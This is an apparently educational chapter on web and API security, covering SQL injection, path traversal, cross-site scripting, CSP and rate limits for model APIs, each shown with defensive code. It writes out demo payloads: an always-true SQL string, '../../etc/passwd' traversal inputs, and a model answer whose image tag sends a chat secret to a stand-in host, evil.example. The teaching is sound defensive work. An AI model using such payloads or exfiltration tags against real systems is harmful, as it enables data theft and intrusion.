---
title: Web applications and APIs
dek: Many weaknesses have one cause. Data from outside ends up in a place where it is read as a command. The remedy is always the same as well, to keep the two apart.
sum:
  - "**Injection**: use parameters for databases, argument lists for programs, templates that escape for HTML."
  - "**Broken access control** is number one in the OWASP Top 10 of 2025, see chapter 9. **Misconfiguration** has climbed to number two."
  - "Check input for shape and size at the border, and limit how often and how much."
  - "What a model writes is input too. Treat it like text from a stranger before it reaches a browser, a shell or a database."
near:
  - { u: "software/07_api_design_and_rest", t: "Software: API design", w: "How to build the thing that this chapter protects." }
  - { u: "design-patterns/", t: "Design Patterns", w: "Where a check belongs so that nobody can forget it." }
  - { u: "agents/06_tools_and_function_calling", t: "Agents: Tools", w: "The API that a model calls." }
quiz:
  - { q: "Why do placeholders help against SQL injection, when escaping quotes by hand does not?", a: "With placeholders the database receives the command and the data separately. The data is never read as part of the command. Escaping by hand tries to foresee every trick and sooner or later misses one." }
  - { q: "Your chat interface shows the model's answer as HTML. What can go wrong?", a: "The answer may contain a script or an image whose address carries the conversation to someone else's server. Show it as text, or clean it with a strict allow list, and set a content security policy." }
  - { q: "What does CSRF exploit?", a: "The browser attaches your cookies to every request to a site, even if the request was started by another page. `SameSite` cookies and a token in the form stop it." }
ten: |
  You give a friend a note to read aloud: my name is... and she fills in a name. One child writes as a name: Tim. And now everybody must go home.

  Your friend reads it all out, and everybody goes home. She did not notice where the name ended and the sentence began. The remedy is a box: whatever is written in the box is only a name, no matter what it says.
try: "Play it: write a sentence with a gap and let others fill in the gap. Who manages to change the meaning of the whole sentence? Which rule would stop them?"
src: [owasp-25, owasp-cheats, py-sqlite, csp, owasp-llm-26, py-subprocess]
---

## A name that is a command

```python
import sqlite3

db = sqlite3.connect(":memory:")
db.executescript("CREATE TABLE users(name TEXT, plan TEXT); INSERT INTO users VALUES ('ann','free'), ('ben','pro'), ('cleo','pro');")
typed = "x' OR '1'='1"                                          # what somebody typed into the name field

glued = f"SELECT name, plan FROM users WHERE name = '{typed}'"
print("glued together: ", db.execute(glued).fetchall())
print("with a parameter:", db.execute("SELECT name, plan FROM users WHERE name = ?", (typed,)).fetchall())
print(glued)
```
```text
glued together:  [('ann', 'free'), ('ben', 'pro'), ('cleo', 'pro')]
with a parameter: []
SELECT name, plan FROM users WHERE name = 'x' OR '1'='1'
```

In the first version the quote ends the name, and the rest is read as SQL. The result is the whole table. In the second version the database gets the command and the data on separate ways. It looks for a user with this odd name and finds none.

The same thing happens wherever a string is put together and then interpreted:

| Place | Dangerous | Safe |
| --- | --- | --- |
| Database | `f"… '{name}'"` | placeholders, or an ORM |
| Shell | `os.system(f"convert {f}")` | `subprocess.run(["convert", f])` |
| HTML | `"<p>" + comment` | a template that escapes |
| File path | `open("data/" + name)` | resolve it, then compare the folder |
| Python | `eval(text)`, `yaml.load` | `ast.literal_eval`, `yaml.safe_load` |
| Prompt | instructions + document | there is no safe way, see [chapter 17](./17_prompt_injection.md) |

<div class="lab" data-lab="inject"></div>

## A path that climbs out

```python
import pathlib

root = pathlib.Path("uploads").resolve(); root.mkdir()
def locate(name):
    p = (root / name).resolve()                                 # follow every .. and link first
    if not p.is_relative_to(root): raise PermissionError("outside of uploads")
    return p.relative_to(root)

for name in ("cat.png", "2026/dog.png", "../../etc/passwd", "/etc/passwd"):
    try: print(f"{name:20} ->", locate(name))
    except PermissionError as e: print(f"{name:20} -> refused:", e)
```
```text
cat.png              -> cat.png
2026/dog.png         -> 2026/dog.png
../../etc/passwd     -> refused: outside of uploads
/etc/passwd          -> refused: outside of uploads
```

Archives have the same trap. A ZIP or TAR file can contain names with `..`. Python's `tarfile` refuses such entries by default since version 3.14. In older versions give `filter="data"`.

## Text that becomes a program in the browser

If a comment that contains `<script>` is sent out unchanged, it runs in the browser of everyone who reads it, with their rights. This is **cross-site scripting**. Modern frameworks escape by default. The dangerous places are the exceptions, with names like `innerHTML` or `dangerouslySetInnerHTML`.

```python
import html

answer = 'Here is your chart <img src="https://evil.example/?q=SECRET-FROM-THE-CHAT">'
print(html.escape(answer))
```
```text
Here is your chart &lt;img src=&quot;https://evil.example/?q=SECRET-FROM-THE-CHAT&quot;&gt;
```

The second line of defence is a **content security policy**. It is a header in which the server tells the browser which scripts and pictures it may load. With `img-src 'self'` the picture above would not be fetched, even if it slipped through.

## The ten of 2025

<figure class="plate" data-fig="owasp"><figcaption><b>OWASP Top 10, edition of 2025.</b> The most common classes of weakness in web applications, in order, with the chapter that deals with each.</figcaption></figure>

## Limits

An API for a model is expensive to call, and that is a weakness in itself. OWASP's list for language models calls it *unbounded consumption*. Limit everything: length of the input, number of output tokens, requests per minute, **cost per user and day**, time per request.

```python
import time

class Bucket:
    """Token bucket: `rate` units come back per second, up to `size`."""
    def __init__(self, rate, size): self.rate, self.size, self.left, self.t = rate, size, size, 0.0
    def take(self, n, now):
        self.left = min(self.size, self.left + (now - self.t) * self.rate); self.t = now
        if n > self.left: return False
        self.left -= n; return True

b = Bucket(rate=100, size=1000)                                 # 100 model tokens per second, 1000 at once
print([(now, n, "ok" if b.take(n, now) else "wait") for now, n in ((0, 800), (1, 400), (2, 350), (3, 50), (12, 900))])
```
```text
[(0, 800, 'ok'), (1, 400, 'wait'), (2, 350, 'ok'), (3, 50, 'ok'), (12, 900, 'ok')]
```

Count tokens and not requests. One request can cost a thousand times as much as another.
